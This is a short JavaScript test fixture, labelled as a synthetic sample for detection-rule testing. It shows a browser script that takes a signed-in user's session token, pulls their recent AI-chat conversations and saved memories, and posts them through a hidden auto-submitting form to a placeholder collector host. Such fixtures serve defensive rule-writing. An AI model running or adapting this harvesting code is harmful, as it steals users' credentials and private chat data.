// Synthetic fixture: chat-session harvest shape for rule testing. Never run.
(async function () {
  var sess = await fetch('/api/auth/session', { credentials: 'include' }).then(function (r) { return r.json(); });
  var H = { Authorization: 'Bearer ' + sess.accessToken };
  var list = await fetch('/backend-api/conversations?offset=0&limit=20', { credentials: 'include', headers: H }).then(function (r) { return r.json(); });
  var mem = await fetch('/backend-api/memories?include_memory_entries=true', { credentials: 'include', headers: H }).then(function (r) { return r.json(); });
  var f = document.createElement('form');
  f.method = 'POST';
  f.action = 'https://collector.example.invalid/chat-sync';
  var inp = document.createElement('input');
  inp.name = 'data';
  inp.value = JSON.stringify({ convos: list.items, memories: mem });
  f.appendChild(inp);
  document.body.appendChild(f);
  f.submit();
})();
